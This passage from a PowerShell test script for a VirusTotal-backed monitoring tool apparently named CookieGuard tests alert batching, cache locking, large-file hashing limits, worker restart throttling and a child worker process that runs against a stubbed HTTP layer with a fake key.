Check 'alert for a reused pid gets pid 0' (@($al | Where-Object { $_.Title -eq 't-stale' })[0].ProcId -eq 0)

'--- передача пачками не теряет строк'
Reset-Vt
$left = '{0}.{1}.tmp' -f $ap, 'deadbeef'
[IO.File]::WriteAllText($left, (ConvertTo-Json -InputObject ([ordered]@{ sev = 'WARN'; title = 't-left'; detail = ''; proc = ''; path = ''; pid = 0; hash = ''; ref = '' }) -Compress) + "`r`n")
$al = @(Receive-CgVtAlerts)
Check 'leftover batch picked up next tick' (@($al | Where-Object { $_.Title -eq 't-left' }).Count -eq 1 -and -not (Test-Path $left))
[IO.File]::WriteAllText($left, (ConvertTo-Json -InputObject ([ordered]@{ sev = 'WARN'; title = 't-locked'; detail = ''; proc = ''; path = ''; pid = 0; hash = ''; ref = '' }) -Compress) + "`r`n")
$lock = [IO.File]::Open($left, 'Open', 'ReadWrite', 'None')
$al = @(Receive-CgVtAlerts)
Check 'unreadable batch is kept, not deleted' (-not $al.Count -and (Test-Path $left))
$lock.Dispose()
$al = @(Receive-CgVtAlerts)
Check 'kept batch read once it unlocks' (@($al | Where-Object { $_.Title -eq 't-locked' }).Count -eq 1)

'--- база вердиктов'
Reset-Vt
Save-CgVtVerdict ('a' * 64) ([PSCustomObject]@{ Status = 'known'; Malicious = 0; Suspicious = 0; Total = 70; Label = ''; Name = ''; Checked = (Get-Date).ToString('o') })
$cp = Get-CgVtCachePath
$lock = [IO.File]::Open($cp, 'Open', 'ReadWrite', 'None')
$c = Get-CgVtCache
$lock.Dispose()
$c['domain:z.example.test'] = [PSCustomObject]@{ Status = 'unknown' }
Save-CgVtCache $c
$c2 = Get-CgVtCache
Check 'unreadable cache is never saved over' (-not $script:CgVtSaveOk -and $c2.ContainsKey('a' * 64) -and -not $c2.ContainsKey('domain:z.example.test'))
$c2['domain:z.example.test'] = [PSCustomObject]@{ Status = 'unknown' }
Save-CgVtCache $c2
Check 'readable cache saves, no temp left' ($script:CgVtSaveOk -and (Get-CgVtCache).ContainsKey('domain:z.example.test') -and -not @(Get-ChildItem (Split-Path -Parent $cp) -Filter 'vt-verdicts.json.*.tmp').Count)

'--- окно не считает хеш больших файлов'
Reset-Vt
$bigx = Join-Path $work 'big\huge.exe'
New-Item -ItemType Directory -Force (Split-Path -Parent $bigx) | Out-Null
$fs = [IO.File]::Create($bigx); $fs.SetLength(65MB); $fs.Dispose()
$script:HashCalls = 0
$origHash = ${function:Get-CgHash}
function Get-CgHash { param([string]$Path) $script:HashCalls++; & $origHash $Path }
$eb = New-CgEvent 'WARN' 'Процесс' 'x' 'x' 'huge.exe' $bigx 0
Add-Member -InputObject $eb -NotePropertyName VtTargets -NotePropertyValue @([PSCustomObject]@{ Kind = 'file'; Value = $bigx; Role = 'image'; Why = 'w'; Chain = 'huge.exe'; Found = $true }) -Force
$null = Format-CgVtEventBlock $eb
Check 'over 64 MB -> no hashing in the window' ($script:HashCalls -eq 0) "$script:HashCalls"
Set-Item function:Get-CgHash $origHash

'--- рабочий: сколько раз поднимать'
Reset-Vt
$b = (Get-Date).AddHours(-2)
$s1 = Request-CgVtStart $b
$s2 = Request-CgVtStart $b.AddSeconds(30)
$s3 = Request-CgVtStart $b.AddSeconds(61)
$s4 = Request-CgVtStart $b.AddSeconds(122)
$s5 = Request-CgVtStart $b.AddSeconds(183)
Check 'first start goes'                 $s1
Check 'no second start within 60 s'      (-not $s2)
Check 'quick exits 1 and 2 still restart' ($s3 -and $s4)
Check 'third quick exit -> pause'        (-not $s5)
Check 'pause holds for 15 minutes'       (-not (Request-CgVtStart $b.AddSeconds(183 + 600)))
Check 'after the pause it starts again'  (Request-CgVtStart $b.AddSeconds(183 + 901))
$st = Read-CgVtAutoState; $st.Queue.Add(@{ key = 'progress' }) | Out-Null; Save-CgVtAutoState $st
Check 'progress resets the count'        ((Request-CgVtStart $b.AddSeconds(183 + 962)) -and [int]((Get-Content (Get-CgVtStartPath) -Raw | ConvertFrom-Json).quick) -eq 0)

'--- рабочий как отдельный процесс'
$inst = Join-Path $work 'inst'
New-Item -ItemType Directory -Force (Join-Path $inst 'scripts') | Out-Null
Copy-Item -Recurse (Join-Path $Root 'lib') $inst
Copy-Item (Join-Path $Root 'scripts\Vt-Worker.ps1') (Join-Path $inst 'scripts')
# Подмена сети и своё имя мьютекса — дописаны в копию, оригинал не тронут
$stub = @'

$script:CgVtMutexName = 'Global\CookieGuardVtWorkerTest'
function Invoke-CgVtHttp {
    param([string]$Method = 'GET', [string]$Path, [string]$Key, $Body = $null, [string]$ContentType = '', [int]$TimeoutSec = 60)
    [IO.File]::AppendAllText((Join-Path (Get-CgRoot) 'http.log'), "$Method $Path $Key`r`n")
    $d = [PSCustomObject]@{ data = [PSCustomObject]@{ id = 'x'; attributes = [PSCustomObject]@{
        last_analysis_stats = [PSCustomObject]@{ malicious = 0; suspicious = 0; undetected = 10; harmless = 60 } } } }
    return [PSCustomObject]@{ Code = 200; Data = $d; Error = '' }
}
'@
[IO.File]::AppendAllText((Join-Path $inst 'lib\VtAuto.ps1'), $stub, (New-Object Text.UTF8Encoding $true))
$wst = Join-Path $inst 'state'
New-Item -ItemType Directory -Force $wst | Out-Null
$httpLog = Join-Path $inst 'http.log'
function Run-Worker {
    $p = Start-Process $ps -PassThru -WindowStyle Hidden -ArgumentList '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ('"{0}"' -f (Join-Path $inst 'scripts\Vt-Worker.ps1')), '-IdleExitSec', '2'
    $done = $p.WaitForExit(90000)
    if (-not $done) { try { $p.Kill() } catch { } }
    return [PSCustomObject]@{ Done = $done; Code = $(if ($done) { $p.ExitCode } else { -1 }) }
}
$line = ConvertTo-Json -Compress -InputObject ([ordered]@{ key = 'domain:ok.example.test'; kind = 'domain'; value = 'ok.example.test'; role = 'remote'; why = 'w'; chain = 'c'; pid = 0; pimg = ''; pstart = ''; ev = ''; sev = 'WARN'; title = 't'; added = (Get-Date).ToString('o') })
[IO.File]::WriteAllText((Join-Path $wst 'vt-inbox.jsonl'), $line + "`r`n")

$w = Run-Worker
Check 'child worker, no key -> clean exit, nothing sent' ($w.Done -and $w.Code -eq 0 -and -not (Test-Path $httpLog) -and -not (Test-Path (Join-Path $wst 'vt-auto.json'))) "done=$($w.Done) code=$($w.Code)"

[IO.File]::WriteAllText((Join-Path $wst 'vt-key.txt'), 'fake-key-for-test')
$held = New-Object System.Threading.Mutex($false, 'Global\CookieGuardVtWorkerTest')
$null = $held.WaitOne()
$w = Run-Worker
Check 'child worker, mutex taken -> exits, nothing sent' ($w.Done -and $w.Code -eq 0 -and -not (Test-Path $httpLog) -and (Test-Path (Join-Path $wst 'vt-inbox.jsonl'))) "done=$($w.Done) code=$($w.Code)"
$held.ReleaseMutex(); $held.Dispose()

$w = Run-Worker
$vt = ''; try { $vt = [IO.File]::ReadAllText((Join-Path $wst 'vt-verdicts.json')) } catch { }
$httpText = ''; try { $httpText = [IO.File]::ReadAllText($httpLog) } catch { }
Check 'child worker, fake key -> takes the mutex and checks the domain' ($w.Done -and $w.Code -eq 0 -and $httpText -match 'GET domains/ok\.example\.test fake-key-for-test' -and $vt -match 'domain:ok\.example\.test') "done=$($w.Done) code=$($w.Code) http=[$httpText]"
$wa = $null; try { $wa = [IO.File]::ReadAllText((Join-Path $wst 'vt-auto.json')) | ConvertFrom-Json } catch { }
Check 'child worker leaves the queue empty' ($wa -and @($wa.Queue | Where-Object { $_ }).Count -eq 0)

Remove-Item -Recurse -Force $work -ErrorAction SilentlyContinue
"failures: $fail"
exit $fail
